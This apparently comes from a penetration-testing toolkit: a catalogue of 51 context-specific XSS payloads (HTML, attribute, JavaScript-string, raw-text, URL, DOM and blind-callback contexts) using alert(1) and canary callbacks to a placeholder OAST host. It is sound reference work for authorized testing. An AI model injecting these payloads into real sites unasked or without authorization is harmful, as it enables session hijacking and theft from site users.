# 02 — XSS Payload Library (Context-Based)

> Curated reference for authorized labs, pentests, and bug-bounty programs. These are harmless execution PoCs using `alert(1)` or non-sensitive callback canaries. They are not universal payloads: choose based on the actual output context and confirm browser behavior.

## How to use this catalogue

1. Identify the exact context first (see `01-XSS-Testing-Workflow.md`).
2. Replace placeholders only where the example says to do so.
3. Try one small, context-matched candidate at a time.
4. URL-encode the request value when needed; do not confuse URL encoding with HTML parsing.
5. Confirm the result in a browser. Reflection alone is not proof.

### Legend

- **No interaction:** may execute on parse/load if browser and insertion conditions permit.
- **Interaction:** requires click, hover, focus, or another event.
- **Context-dependent:** only makes sense at the specified insertion point.
- **Decode probe:** tests a transformation; it is not automatically executable.

---

## A. Baseline HTML / element candidates

Use when the input is parsed as HTML markup (not when it is safely inserted as text with `textContent`).

### 1. Basic script element

```html
<script>alert(1)</script>
```

- Context: HTML body / HTML parsing context that permits script elements.
- Trigger: script parsing; dynamic insertion behavior may differ.
- Purpose: baseline test when `script` is not filtered.

### 2. Mixed-case script element

```html
<ScRiPt>alert(1)</sCrIpT>
```

- Context: HTML parsing context.
- Purpose: identify case-sensitive denylist mistakes.
- Limitation: modern filters commonly normalize case.

### 3. SVG load handler

```html
<svg onload=alert(1)>
```

- Context: HTML/SVG markup.
- Trigger: load event; usually no click required.
- Purpose: test whether non-script elements and event attributes survive.

### 4. Image error handler

```html
<img src=x onerror=alert(1)>
```

- Context: HTML markup.
- Trigger: failed image load.
- Purpose: common event-handler PoC.

### 5. Video source error handler

```html
<video><source src=x onerror=alert(1)></video>
```

- Context: HTML markup.
- Trigger: media/source error; verify in the target browser.

### 6. Audio error handler

```html
<audio src=x onerror=alert(1)>
```

- Context: HTML markup.
- Trigger: media error; browser behavior can vary.

### 7. Details toggle handler

```html
<details open ontoggle=alert(1)>x</details>
```

- Context: HTML markup.
- Trigger: toggle event when the element's open state changes; event timing is browser/insertion dependent.

### 8. Iframe srcdoc

```html
<iframe srcdoc="<script>alert(1)</script>"></iframe>
```

- Context: HTML markup allowing iframe and `srcdoc`.
- Trigger: iframe document parsing.
- Limitation: iframe restrictions, sandbox attributes, CSP, or sanitizer policy may prevent execution.

### 9. Input autofocus

```html
<input autofocus onfocus=alert(1)>
```

- Context: HTML markup.
- Trigger: focus; automatic focus is not guaranteed in every browser or insertion scenario.

### 10. Textarea autofocus

```html
<textarea autofocus onfocus=alert(1)>x</textarea>
```

- Context: HTML markup.
- Trigger: focus; verify actual browser behavior.

### 11. Marquee start event

```html
<marquee onstart=alert(1)>x</marquee>
```

- Context: HTML markup in browsers that support this legacy element/event.
- Limitation: non-standard/legacy behavior; low-priority test.

### 12. Custom element with hover event

```html
<xss-test onmouseover=alert(1)>hover me</xss-test>
```

- Context: HTML markup where unknown/custom element names are allowed.
- Trigger: hover; this is not automatic.
- Purpose: check whether a filter blocks only a list of known tag names.

### 13. Generic div pointer event

```html
<div onpointerenter=alert(1)>move pointer here</div>
```

- Context: HTML markup.
- Trigger: pointer enters the element.

### 14. Body load handler

```html
<body onload=alert(1)>
```

- Context: full document/body creation.
- Limitation: generally not a reliable payload for an injected fragment inside an already-loaded page.

---

## B. Quoted HTML attribute breakouts

Use only after confirming the value is inside a quoted attribute. The payload must match the quote type and the surrounding markup.

### 15. Break out of a double-quoted value with focus

```text
" autofocus onfocus=alert(1) x="
```

- Context: `<input value="USER">`.
- Trigger: focus; autofocus may depend on browser conditions.

### 16. Break out of a double-quoted value with hover

```text
" onmouseover=alert(1) x="
```

- Context: a rendered element with a double-quoted attribute.
- Trigger: hover.

### 17. Break out of a single-quoted value with focus

```text
' autofocus onfocus=alert(1) x='
```

- Context: `<input value='USER'>`.

### 18. Break out of a single-quoted value with hover

```text
' onmouseover=alert(1) x='
```

- Context: single-quoted attribute.

### 19. Unquoted attribute creates a new event attribute

```text
x onmouseover=alert(1)
```

- Context: `<input value=USER>` (unquoted value).
- Trigger: hover if the resulting element supports it.
- Limitation: whitespace and attribute parsing must survive filtering.

### 20. Unquoted attribute with focus

```text
autofocus onfocus=alert(1)
```

- Context: an unquoted attribute value where whitespace terminates the value.
- Trigger: focus; autofocus is browser-dependent.

### 21. Close a quoted attribute and inject SVG

```html
"><svg onload=alert(1)>
```

- Context: double-quoted attribute where `>` can terminate the current tag.

### 22. Close a single-quoted attribute and inject an image

```html
'><img src=x onerror=alert(1)>
```

- Context: single-quoted attribute.

---

## C. JavaScript string / code contexts

These examples are not HTML payloads. Use only when the reflection is inside executable JavaScript and you understand the surrounding syntax.

### 23. Break out of a single-quoted JS string

```javascript
';alert(1);//
```

- Context: `const value = 'USER';`
- `';` closes the string and statement; `//` comments out a trailing quote/characters where applicable.

### 24. Break out of a double-quoted JS string

```javascript
";alert(1);//
```

- Context: `const value = "USER";`

### 25. Break out of a template literal

```javascript
`;alert(1);//
```

- Context: ``const value = `USER`;``
- Must match the exact template-literal position.

### 26. Template-literal expression

```javascript
${alert(1)}
```

- Context: inside the content of a JavaScript template literal.
- Limitation: outside a template literal this is not a standalone XSS payload.

### 27. Existing JavaScript expression context

```javascript
alert(1)
```

- Context: input is already inserted as JavaScript code/expression, not inside a quoted string.

### 28. Unicode escape in an identifier

```javascript
\u0061lert(1)
```

- Context: JavaScript code/identifier parsing.
- `\u0061` represents `a`; this may evade a literal keyword match.
- Limitation: inside an ordinary string, this is string content—not a function call.

### 29. Construct a function property name

```javascript
window['al'+'ert'](1)
```

- Context: JavaScript expression.
- Purpose: demonstrate why literal keyword matching is weak.

---

## D. HTML comments and raw-text element contexts

Only test the closing element that matches the actual parent context. These do not work as generic payloads.

### 30. Escape an HTML comment

```html
--><svg onload=alert(1)>
```

- Context: input is placed inside `<!-- USER -->`.

### 31. Escape a title element

```html
</title><svg onload=alert(1)>
```

- Context: content of a `<title>` element.

### 32. Escape a textarea element

```html
</textarea><svg onload=alert(1)>
```

- Context: content of a `<textarea>` element.

### 33. Escape a style element

```html
</style><svg onload=alert(1)>
```

- Context: content of a `<style>` element. CSP and the page's parser state still matter.

### 34. Escape a script element's raw text

```html
</script><svg onload=alert(1)>
```

- Context: attacker-controlled data is placed inside a script element's raw-text content.
- Important: HTML parsing recognizes a closing script tag even when it appears inside a JavaScript string; exact response placement matters.

---

## E. URL / href contexts

These require an actual URL-bearing attribute and often a user click. Modern browser restrictions and URL validation may block them.

### 35. JavaScript URL

```text
javascript:alert(1)
```

- Context: an `href` or other URL context that permits JavaScript URLs.
- Trigger: navigation/activation, often a click.

### 36. Mixed-case JavaScript scheme

```text
JaVaScRiPt:alert(1)
```

- Context: same as above.
- Purpose: test case-normalization behavior; URL schemes are case-insensitive.

### 37. HTML character reference inside an HTML attribute

```html
javascript:&#97;lert(1)
```

- Context: HTML attribute value such as `href`.
- `&#97;` becomes `a` during HTML parsing, before URL handling.
- Limitation: character references are not a universal way to encode text inside every context.

---

## F. Filter / normalization probes

These entries test parser or decoder differences. They are not guaranteed executable and should be treated as diagnostic probes.

### 38. Mixed-case event-attribute probe

```html
<img src=x oNeRrOr=alert(1)>
```

- Goal: check whether an event-attribute denylist uses case-sensitive matching.
- HTML attribute names are case-insensitive to the browser.

### 39. Actual tab between element and attribute

```html
<svg	onload=alert(1)>
```

- There must be a real tab character between `svg` and `onload`.
- Literal `%09` is not automatically converted into a tab by the HTML parser.

### 40. Slash separator variation

```html
<svg/onload=alert(1)>
```

- Goal: test browser-compatible parsing versus simplistic filters.
- Not a universal separator; verify the final DOM.

### 41. HTML-entity representation probe

```text
&#x3C;svg onload=alert(1)&#x3E;
```

- Goal: observe HTML entity decoding.
- In ordinary HTML text, the decoded angle brackets are text characters; they are not automatically reparsed as a new HTML element.
- May matter only if another unsafe decoding/reparse step exists.

### 42. URL-encoded markup probe

```text
%3Csvg%20onload%3Dalert(1)%3E
```

- Goal: test whether a server/framework URL-decodes before inserting into an HTML parsing sink.
- URL encoding by itself does not make the browser parse an HTML tag.

### 43. Double-URL-encoded probe

```text
%253Csvg%2520onload%253Dalert(1)%253E
```

- Goal: test a suspected two-stage URL-decoding path.
- This only becomes markup if the application performs the necessary decoding and then places it in an unsafe HTML context.

### 44. Unicode escape inside a property-name string

```javascript
window['\u0061lert'](1)
```

- Goal: demonstrate that JavaScript string escapes are decoded before property lookup.
- Context: JavaScript expression.
- Not a replacement for breaking out of an HTML or attribute context.

---

## G. DOM XSS source probes

The following are examples of input values to try only after identifying a relevant client-side source and sink. URL-decode/encode them as required by the request location.

### 45. Query-string HTML source

```text
?q=<img src=x onerror=alert(1)>
```

- Relevant when client-side code reads `location.search` and sends the value to an HTML-parsing sink.
- Example sinks: `innerHTML`, `insertAdjacentHTML`, `document.write`.

### 46. Hash-fragment source

```text
#<img src=x onerror=alert(1)>
```

- Relevant when code reads `location.hash` and inserts it unsafely.
- Hash fragments are not sent to the server in the HTTP request.

### 47. URL/redirect source

```text
?returnUrl=javascript:alert(1)
```

- Relevant only if client code assigns the value to a URL-bearing sink such as `location`, `href`, or a similar navigation property without safe scheme validation.
- Check whether the browser and application permit the scheme.

### 48. postMessage source concept

```javascript
window.postMessage('<img src=x onerror=alert(1)>', '*')
```

- This is a controlled sender-side test example, not a standalone URL payload.
- A vulnerable receiver must accept the message and pass its data to an unsafe sink without validating `event.origin` and the message structure.

---

## H. Stored / blind XSS canaries

### 49. Stored HTML marker

```html
<img src=x onerror=alert(1)>
```

- Submit to a permitted stored field, then inspect the page where that field is rendered.
- Use a test account and a non-sensitive value.

### 50. Harmless external callback canary

```html
<img src="https://YOUR-OAST-HOST/xss-canary-UNIQUE-ID">
```

- Use only an OAST host you control or a program-approved service.
- This proves an external resource request, not necessarily JavaScript execution.
- Do not append `document.cookie`, form values, tokens, or page contents.

### 51. Script-execution callback canary

```html
<script>fetch('https://YOUR-OAST-HOST/xss-canary-UNIQUE-ID')</script>
```

- Use only when script execution and outbound callbacks are explicitly allowed.
- A callback is evidence to correlate, not by itself proof of account compromise.
- Never include sensitive browser data in the callback.

---

## Quick payload selection table

| Observed context | Start with |
|---|---|
| HTML body | 1, 3, 4 |
| Script tag blocked, other tags survive | 3–13 |
| Double-quoted attribute | 15, 16, 21 |
| Single-quoted attribute | 17, 18, 22 |
| Unquoted attribute | 19, 20 |
| Single-quoted JS string | 23 |
| Double-quoted JS string | 24 |
| Template literal | 25, 26 |
| JavaScript expression | 27–29 |
| HTML comment | 30 |
| `title` / `textarea` / `style` / `script` raw text | 31–34 |
| `href` / URL sink | 35–37 |
| Suspected decoder mismatch | 41–44 |
| DOM `location.search` / `hash` | 45–47 |
| `postMessage` | 48 plus receiver-side analysis |
| Stored field | 49 then inspect the render location |
| Blind callback | 50 or 51, subject to program rules |

## What not to do

- Do not try all 51 entries blindly against every parameter.
- Do not call a reflected value XSS until the browser interprets it as executable code.
- Do not assume a payload works in every browser or insertion method.
- Do not use credential theft, cookie exfiltration, keylogging, or phishing payloads to prove impact. Use a harmless PoC and test accounts.
- Do not treat encoded markup as executable unless the application decodes and reparses it into an unsafe context.

## Maintenance rule

Keep the catalogue around **40–60 distinct, useful entries**, not hundreds of near-duplicates. Add a payload only when it demonstrates a meaningful context, parser behavior, or filter transformation. Record the exact context and browser conditions whenever you learn a new variant.
